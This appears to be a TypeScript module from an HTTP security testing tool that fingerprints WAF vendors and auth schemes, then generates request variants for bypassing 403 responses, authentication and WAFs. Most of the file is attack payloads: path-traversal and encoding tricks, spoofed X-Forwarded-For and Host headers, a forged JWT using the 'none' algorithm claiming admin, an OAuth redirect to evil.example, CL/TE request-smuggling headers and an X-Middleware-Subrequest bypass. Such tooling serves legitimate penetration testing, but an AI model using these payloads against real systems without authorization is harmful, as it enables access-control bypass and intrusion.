import type { ComposeRequest, Headers, Transaction } from './model'
import { bypassVariants, type BypassVariant } from './bypass'

export type AuthModule =
    | 'auth::jwt'
    | 'auth::oauth2_oidc'
    | 'auth::saml'
    | 'auth::wsfed'
    | 'auth::cas'
    | 'auth::chain'
    | 'auth::common'

export type Bypass403Submodule =
    | 'security::bypass403.path'
    | 'security::bypass403.method'
    | 'security::bypass403.header'
    | 'security::bypass403.ip'
    | 'security::bypass403.host'
    | 'security::bypass403.encoding'
    | 'security::bypass403.case'
    | 'security::bypass403.original'

export type WafSubmodule =
    | 'security::waf.padding'
    | 'security::waf.headers'
    | 'security::waf.content-type'
    | 'security::waf.transfer-encoding'
    | 'security::waf.encoding'
    | 'security::waf.protocol'

export type SecurityModule = AuthModule | 'security::bypass403' | 'security::waf'
export type SecuritySubmodule = Bypass403Submodule | WafSubmodule

export const WAF_SUBMODULES: WafSubmodule[] = [
    'security::waf.padding',
    'security::waf.headers',
    'security::waf.content-type',
    'security::waf.transfer-encoding',
    'security::waf.encoding',
    'security::waf.protocol'
]
export const BYPASS403_SUBMODULES: Bypass403Submodule[] = [
    'security::bypass403.path',
    'security::bypass403.method',
    'security::bypass403.header',
    'security::bypass403.ip',
    'security::bypass403.host',
    'security::bypass403.encoding',
    'security::bypass403.case',
    'security::bypass403.original'
]

const header = (headers: Headers, name: string): string | undefined =>
    Object.entries(headers).find(([k]) => k.toLowerCase() === name.toLowerCase())?.[1]

const allHeaders = (t: Transaction): Headers => ({
    ...(t.requestHeaders ?? {}),
    ...(t.responseHeaders ?? {})
})

/** One passive WAF fingerprint signal. */
export interface WafSignal {
    vendor: 'cloudflare' | 'aws' | 'akamai' | 'azure' | 'sucuri' | 'f5' | 'imperva'
    confidence: 'high' | 'medium' | 'low'
    evidence: string[]
}

/** WAF record attached to a transaction. */
export interface WafRecord {
    vendor: WafSignal['vendor']
    confidence: WafSignal['confidence']
    evidence: string[]
    probe: 'passive' | 'active'
    /** OOB interaction id this probe is tied to, when a callback confirms the bypass. */
    oobInteractionId?: string
}

const wafSignatures: Record<
    string,
    (h: Headers, body: string, server: string | undefined) => string[]
> = {
    cloudflare: (h, _b, server) => {
        const ev: string[] = []
        if (h['cf-ray']) ev.push(`header cf-ray: ${h['cf-ray']}`)
        if (server?.includes('cloudflare')) ev.push(`server: ${server}`)
        return ev
    },
    aws: (h, _b, _server) => {
        const ev: string[] = []
        for (const [k, v] of Object.entries(h)) {
            if (/awselb|x-amzn-waf|x-amzn-requestid/i.test(k)) ev.push(`header ${k}: ${v}`)
        }
        return ev
    },
    akamai: (h, _b, server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/^akamai-|x-akamai-/i.test(k)) ev.push(`header ${k}`)
        }
        if (server?.includes('AkamaiGHost')) ev.push(`server: ${server}`)
        return ev
    },
    azure: (h, _b, server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/x-azure-ref|x-azure-/i.test(k)) ev.push(`header ${k}: ${h[k]}`)
        }
        if (server?.includes('Microsoft-HTTPAPI')) ev.push(`server: ${server}`)
        return ev
    },
    sucuri: (h, _b, server) => {
        const ev: string[] = []
        if (h['x-sucuri']) ev.push(`header x-sucuri: ${h['x-sucuri']}`)
        if (server?.includes('Sucuri/Cloudproxy')) ev.push(`server: ${server}`)
        return ev
    },
    f5: (h, _b, server) => {
        const ev: string[] = []
        for (const [k, v] of Object.entries(h)) {
            if (/via/i.test(k) && /f5|big-ip/i.test(v)) ev.push(`header ${k}: ${v}`)
            if (/^server$/i.test(k) && /bigip/i.test(v)) ev.push(`header ${k}: ${v}`)
        }
        return ev
    },
    imperva: (h, _b, _server) => {
        const ev: string[] = []
        for (const [k] of Object.entries(h)) {
            if (/x-imperva|incapsula/i.test(k)) ev.push(`header ${k}`)
        }
        return ev
    }
}

const wafVendors = ['cloudflare', 'aws', 'akamai', 'azure', 'sucuri', 'f5', 'imperva'] as const

/** Detect which WAF vendors apply to a captured transaction (passive fingerprinting only). */
export function detectWaf(t: Transaction): WafSignal[] {
    const h = allHeaders(t)
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const server = h['server']
    const signals: WafSignal[] = []
    for (const vendor of wafVendors) {
        const evidence = wafSignatures[vendor](h, body, server)
        if (evidence.length) {
            signals.push({
                vendor,
                confidence: evidence.length >= 2 ? 'high' : 'medium',
                evidence
            })
        }
    }
    return signals
}

/** All security modules that apply to one captured transaction. */
export function detectSecurityModules(t: Transaction): SecurityModule[] {
    const modules: SecurityModule[] = []
    for (const m of detectAuthModules(t)) modules.push(m)
    if (t.status === 401 || t.status === 403) modules.push('security::bypass403')
    for (const w of detectWaf(t)) modules.push('security::waf')
    return modules
}

const jwtRe = /eyJ[\w-]+\.[\w-]+\.[\w-]*/
const contains = (re: RegExp, ...values: (string | undefined)[]) =>
    values.some((value) => value !== undefined && re.test(value))

/** Detect which authentication modules apply to a captured transaction. */
export function detectAuthModules(t: Transaction): AuthModule[] {
    const modules: AuthModule[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const authz = header(all, 'authorization') ?? ''
    const wwwAuth = header(all, 'www-authenticate') ?? ''
    const cookie = header(all, 'cookie') ?? header(all, 'set-cookie') ?? ''
    const location = header(all, 'location') ?? ''
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`
    const url = t.url?.toLowerCase() ?? ''

    const jwtLike = contains(jwtRe, authz, cookie)
    const bearer = /^bearer\s/i.test(authz)
    const basic = /^basic\s/i.test(authz)

    if (jwtLike) modules.push('auth::jwt')
    if (bearer && !jwtLike) modules.push('auth::oauth2_oidc')
    if (
        !modules.includes('auth::oauth2_oidc') &&
        (/access_token|openid-configuration/i.test(body) ||
            /bearer/i.test(wwwAuth) ||
            /oauth/i.test(location))
    )
        modules.push('auth::oauth2_oidc')
    if (/SAMLRequest|SAMLResponse|urn:oasis:names:tc:SAML:2.0:/i.test(body))
        modules.push('auth::saml')
    if (/wa=|wresult|wsfed|WS-Federation/i.test(body) || /wsfed/i.test(url))
        modules.push('auth::wsfed')
    if (/[?&]ticket=/.test(url) || /cas/i.test(url)) modules.push('auth::cas')
    const signals = [bearer, basic, !!wwwAuth, /cookie/i.test(Object.keys(all).join(','))].filter(
        Boolean
    ).length
    if (signals >= 2) modules.push('auth::chain')
    modules.push('auth::common')
    return modules
}

/** Same request with a new raw path, keeping its query string. */
function withPath(request: ComposeRequest, path: string): ComposeRequest {
    const url = new URL(request.url)
    const q = path.indexOf('?')
    if (q >= 0) {
        url.pathname = path.slice(0, q)
        url.search = path.slice(q)
    } else {
        url.pathname = path
    }
    return { ...request, url: url.toString() }
}

/** Same request with one header replaced (or added). */
function withHeader(request: ComposeRequest, name: string, value: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers: { ...headers, [name]: value } }
}

/** Same request without the named header. */
function withoutHeader(request: ComposeRequest, name: string): ComposeRequest {
    const headers = Object.fromEntries(
        Object.entries(request.headers).filter(([key]) => key.toLowerCase() !== name.toLowerCase())
    )
    return { ...request, headers }
}

/** One fuzz probe per supported security module; `auth::common` is always present. */
export function securityVariants(
    request: ComposeRequest,
    module: SecurityModule | SecuritySubmodule,
    enabledTests?: Set<string>
): BypassVariant[] {
    const variants: BypassVariant[] = []
    const push = (label: string, req: ComposeRequest) => variants.push({ label, request: req })

    const enabled = enabledTests ?? new Set([...BYPASS403_SUBMODULES, ...WAF_SUBMODULES])

    /** Cross-cutting probes that apply to every authenticated request. */
    const shared: [string, ComposeRequest][] = [
        ['Strip Authorization', withoutHeader(request, 'authorization')],
        ['X-Forwarded-For spoof', withHeader(request, 'x-forwarded-for', '127.0.0.1')],
        ['X-Original-URL override', withHeader(request, 'x-original-url', request.url)],
        ['Method swap', { ...request, method: request.method === 'GET' ? 'POST' : 'GET' }]
    ]
    for (const [label, req] of shared) push(label, req)

    const base = new URL(request.url).pathname
    const session = `session=${encodeURIComponent(request.url)}`
    if (module === 'auth::jwt') {
        push(
            'JWT: none algorithm',
            withHeader(
                request,
                'authorization',
                'Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
            )
        )
        push('JWT: path traversal', withPath(request, `/${base.replace(/^\/+/, '')}/..%2fadmin`))
    } else if (module === 'auth::oauth2_oidc') {
        push('OAuth: introspection bypass', withHeader(request, 'authorization', 'Bearer invalid'))
        push('OAuth: redirect URI', withPath(request, `${base}?redirect_uri=https://evil.example`))
    } else if (module === 'auth::saml') {
        push('SAML: force consumer URL', withHeader(request, 'content-type', 'application/saml'))
        push(
            'SAML: replay request',
            withPath(request, `${base}?SAMLRequest=${encodeURIComponent(session)}`)
        )
    } else if (module === 'auth::wsfed') {
        push('WS-Fed: sign-in wa', withPath(request, `${base}?wa=wsignin1.0`))
        push('WS-Fed: wherereferrer', withHeader(request, 'referer', request.url))
    } else if (module === 'auth::cas') {
        push('CAS: service ticket', withPath(request, `${base}?ticket=ST-fake`))
        push('CAS: renew', withPath(request, `${base}?ticket=ST-fake&renew=true`))
    } else if (module === 'auth::chain') {
        push('Chain: drop secondary auth', withoutHeader(request, 'authorization'))
        push('Chain: clear cookies', withHeader(request, 'cookie', ''))
    } else if (module === 'security::bypass403' || module.startsWith('security::bypass403.')) {
        for (const variant of categorizedBypassVariants(
            request,
            module as 'security::bypass403' | Bypass403Submodule,
            enabled
        ))
            push(variant.label, variant.request)
    } else if (module === 'security::waf' || module.startsWith('security::waf.')) {
        for (const [label, req] of categorizedWafVariants(
            request,
            module as 'security::waf' | WafSubmodule,
            enabled
        ))
            push(label, req)
    }
    // auth::common and unknown modules: only the shared cross-cutting probes above.
    return variants
}

/** Categorized bypass403 variants by submodule. */
export function categorizedBypassVariants(
    request: ComposeRequest,
    module: 'security::bypass403' | Bypass403Submodule,
    enabledTests: Set<string>
): BypassVariant[] {
    const url = new URL(request.url)
    const path = url.pathname
    const trimmed = path !== '/' ? path.replace(/\/+$/, '') : path
    const lastSlash = trimmed.lastIndexOf('/')
    const last = trimmed.slice(lastSlash + 1)
    const parent = trimmed.slice(0, lastSlash) || ''
    const variants: BypassVariant[] = []
    const add = (label: string, next: ComposeRequest) => variants.push({ label, request: next })

    const isPath = module === 'security::bypass403' || module === 'security::bypass403.path'
    const isMethod = module === 'security::bypass403' || module === 'security::bypass403.method'
    const isHeader = module === 'security::bypass403' || module === 'security::bypass403.header'
    const isIp = module === 'security::bypass403' || module === 'security::bypass403.ip'
    const isHost = module === 'security::bypass403' || module === 'security::bypass403.host'
    const isEncoding = module === 'security::bypass403' || module === 'security::bypass403.encoding'
    const isCase = module === 'security::bypass403' || module === 'security::bypass403.case'
    const isOriginal = module === 'security::bypass403' || module === 'security::bypass403.original'

    if (isOriginal && enabledTests.has('security::bypass403.original')) add('original', request)
    if (isPath && enabledTests.has('security::bypass403.path')) {
        const suffix = [
            '/',
            '//',
            '/.',
            '/..',
            '/..;/',
            '/.;/',
            '/%2e/',
            '/%2e%2e/',
            '/%2f',
            '/%252f',
            '/%20',
            '/%09',
            '/%00',
            '/%23',
            '/%3f',
            '.json',
            '.html',
            '.css',
            '.js',
            '.bak',
            '~',
            ';',
            '/;',
            '?'
        ]
        const prefix = [
            '//',
            '/./',
            '/../',
            '/%2e%2e/',
            '/%2f/',
            '/%252f/',
            '/..;/',
            '/;/',
            '/%09/',
            '/%00/',
            '/%20/',
            '/%23/'
        ]
        const middle = [
            '%2f',
            '%252f',
            '%2e',
            '%2e%2e',
            '..;/',
            '.;/',
            '%09',
            '%00',
            '%20',
            '%23',
            ';'
        ]
        for (const tail of suffix)
            add(`suffix:${tail}`, withPath(request, (trimmed === '/' ? '' : trimmed) + tail))
        for (const head of prefix)
            add(`prefix:${head}`, withPath(request, head + (trimmed === '/' ? '' : trimmed)))
        for (const filler of middle) {
            add(`mid:${filler}`, withPath(request, `${parent}/${filler}${last}`))
            add(`mid:${filler}/`, withPath(request, `${trimmed}/${filler}`))
        }
    }
    if (isCase && enabledTests.has('security::bypass403.case')) {
        add('case:upper', withPath(request, path.toUpperCase()))
        add('case:lower', withPath(request, path.toLowerCase()))
        add('case:last', withPath(request, trimmed.slice(0, -1) + last.slice(-1).toUpperCase()))
    }
    if (isEncoding && enabledTests.has('security::bypass403.encoding') && last) {
        const pct = (char: string) => '%' + char.charCodeAt(0).toString(16).padStart(2, '0')
        add(
            `encode:first:${pct(last[0])}`,
            withPath(request, `${parent}/${pct(last[0])}${last.slice(1)}`)
        )
        add(
            `encode:last:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}${pct(last.slice(-1))}`)
        )
        add(
            `encode:double:${pct(last.slice(-1))}`,
            withPath(request, `${parent}/${last.slice(0, -1)}%25${pct(last.slice(-1)).slice(1)}`)
        )
    }
    if (isMethod && enabledTests.has('security::bypass403.method')) {
        const methods = ['GET', 'POST', 'PUT', 'PATCH', 'DELETE', 'OPTIONS', 'TRACE', 'HEAD']
        for (const method of methods)
            if (method !== request.method) add(`method:${method}`, { ...request, method })
    }
    if (isHeader && enabledTests.has('security::bypass403.header')) {
        const urlHeaders = [
            'X-Original-URL',
            'X-Rewrite-URL',
            'X-Override-URL',
            'X-Forwarded-URI',
            'X-Forwarded-Path',
            'X-Original-URI'
        ]
        for (const name of urlHeaders) {
            add(`header:${name}`, withHeader(request, name, `${path}${url.search}`))
            add(`root:${name}`, withHeader(withPath(request, '/'), name, `${path}${url.search}`))
        }
    }
    if (isIp && enabledTests.has('security::bypass403.ip')) {
        const ipHeaders = [
            'X-Forwarded-For',
            'X-Real-IP',
            'X-Client-IP',
            'X-Originating-IP',
            'X-Remote-IP',
            'X-Remote-Addr',
            'CF-Connecting-IP',
            'True-Client-IP'
        ]
        for (const name of ipHeaders) add(`ip:${name}`, withHeader(request, name, '127.0.0.1'))
    }
    if (isHost && enabledTests.has('security::bypass403.host')) {
        for (const [name, value] of [
            ['X-Forwarded-Host', 'localhost'],
            ['X-Host', 'localhost'],
            ['Host', 'localhost'],
            ['X-Forwarded-Proto', 'https'],
            ['X-Forwarded-Scheme', 'https'],
            ['X-Forwarded-SSL', 'on'],
            ['Front-End-Https', 'on'],
            ['X-Url-Scheme', 'https'],
            ['X-Forwarded-Port', '443'],
            ['X-Port', '443'],
            ['Forwarded', 'for=127.0.0.1;proto=https;host=localhost'],
            ['X-Middleware-Subrequest', 'middleware:middleware:middleware:middleware:middleware']
        ] as const)
            add(`header:${name}`, withHeader(request, name, value))
    }

    // Deduplicate: several tricks can produce the same request.
    const seen = new Set<string>()
    return variants.filter(({ request: r }) => {
        const key = `${r.method} ${r.url} ${JSON.stringify(r.headers)} ${r.body}`
        if (seen.has(key)) return false
        seen.add(key)
        return true
    })
}

/** Categorized WAF variants by submodule. */
export function categorizedWafVariants(
    request: ComposeRequest,
    module: 'security::waf' | WafSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const isPadding = module === 'security::waf' || module === 'security::waf.padding'
    const isHeaders = module === 'security::waf' || module === 'security::waf.headers'
    const isContentType = module === 'security::waf' || module === 'security::waf.content-type'
    const isTransferEncoding =
        module === 'security::waf' || module === 'security::waf.transfer-encoding'
    const isEncoding = module === 'security::waf' || module === 'security::waf.encoding'
    const isProtocol = module === 'security::waf' || module === 'security::waf.protocol'

    const techniques: [string, (request: ComposeRequest) => ComposeRequest][] = []
    if (isPadding && enabledTests.has('security::waf.padding')) {
        techniques.push(['WAF: pad body', padBody])
        techniques.push(['WAF: pad param', padParam])
    }
    if (isHeaders && enabledTests.has('security::waf.headers')) {
        techniques.push(['WAF: X-Forwarded-For', hdrXff])
        techniques.push(['WAF: duplicate headers', hdrDupe])
    }
    if (isContentType && enabledTests.has('security::waf.content-type')) {
        techniques.push(['WAF: switch content-type', ctSwitch])
        techniques.push(['WAF: force JSON parse', parseJson])
        techniques.push(['WAF: force multipart parse', parseMultipart])
        techniques.push(['WAF: force XML parse', parseXml])
    }
    if (isTransferEncoding && enabledTests.has('security::waf.transfer-encoding')) {
        techniques.push(['WAF: chunked transfer-encoding', chunked])
        techniques.push(['WAF: smuggle CL/TE', smuggleClte])
    }
    if (isEncoding && enabledTests.has('security::waf.encoding')) {
        techniques.push(['WAF: double-encode query', encodeDouble])
        techniques.push(['WAF: unicode-escape path', encodeUnicode])
    }
    if (isProtocol && enabledTests.has('security::waf.protocol')) {
        techniques.push(['WAF: downgrade https to http', protoDowngrade])
    }
    return techniques.map(([label, apply]) => [label, apply(request)])
}

/** Padded junk appended to a body or query param for WAF padding probes. */
const PADDING = 'A'.repeat(4096)

function padBody(request: ComposeRequest): ComposeRequest {
    const body = request.body ? `${request.body}\n${PADDING}` : PADDING
    return { ...request, body }
}

function padParam(request: ComposeRequest): ComposeRequest {
    const url = new URL(request.url)
    url.searchParams.set('x_waf_pad', PADDING)
    return { ...request, url: url.toString() }
}

function hdrXff(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'x-forwarded-for', '127.0.0.1')
}

function hdrDupe(request: ComposeRequest): ComposeRequest {
    let req = withHeader(request, 'x-original-url', request.url)
    req = withHeader(req, 'x-rewrite-url', request.url)
    return req
}

function ctSwitch(request: ComposeRequest): ComposeRequest {
    const headers: Headers = {}
    let set = false
    for (const [name, value] of Object.entries(request.headers)) {
        if (name.toLowerCase() === 'content-type') {
            headers[name] =
                request.body && request.body.trim()
                    ? 'application/x-www-form-urlencoded'
                    : 'text/plain'
            set = true
        } else headers[name] = value
    }
    if (!set) headers['content-type'] = 'text/plain'
    return { ...request, headers }
}

function chunked(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'transfer-encoding', 'chunked')
}

function smuggleClte(request: ComposeRequest): ComposeRequest {
    let req = withHeader(request, 'content-length', '0')
    req = withHeader(req, 'transfer-encoding', 'chunked')
    return req
}

function parseJson(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'application/json')
}

function parseMultipart(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'multipart/form-data; boundary=----WafBoundary----')
}

function parseXml(request: ComposeRequest): ComposeRequest {
    return withHeader(request, 'content-type', 'application/xml')
}

function encodeDouble(request: ComposeRequest): ComposeRequest {
    try {
        const url = new URL(request.url)
        for (const [name, value] of url.searchParams.entries()) {
            url.searchParams.set(name, encodeURIComponent(encodeURIComponent(value)))
        }
        return { ...request, url: url.toString() }
    } catch {
        return request
    }
}

function encodeUnicode(request: ComposeRequest): ComposeRequest {
    try {
        const url = new URL(request.url)
        const segs = url.pathname.split('/').map((s) =>
            s
                ? Array.from(s)
                      .map((c) => `&#${c.charCodeAt(0)};`)
                      .join('')
                : s
        )
        url.pathname = segs.join('/')
        return { ...request, url: url.toString() }
    } catch {
        return request
    }
}

function protoDowngrade(request: ComposeRequest): ComposeRequest {
    const url = request.url.replace(/^https:/i, 'http:')
    return url === request.url ? request : { ...request, url }
}

const WAF_TECHNIQUES: [string, (request: ComposeRequest) => ComposeRequest][] = [
    ['WAF: pad body', padBody],
    ['WAF: pad param', padParam],
    ['WAF: X-Forwarded-For', hdrXff],
    ['WAF: duplicate headers', hdrDupe],
    ['WAF: switch content-type', ctSwitch],
    ['WAF: chunked transfer-encoding', chunked],
    ['WAF: smuggle CL/TE', smuggleClte],
    ['WAF: force JSON parse', parseJson],
    ['WAF: force multipart parse', parseMultipart],
    ['WAF: force XML parse', parseXml],
    ['WAF: double-encode query', encodeDouble],
    ['WAF: unicode-escape path', encodeUnicode],
    ['WAF: downgrade https to http', protoDowngrade]
]

/** One passive+active WAF bypass probe per technique. */
export function wafVariants(request: ComposeRequest): [string, ComposeRequest][] {
    return WAF_TECHNIQUES.map(([label, apply]) => [label, apply(request)])
}
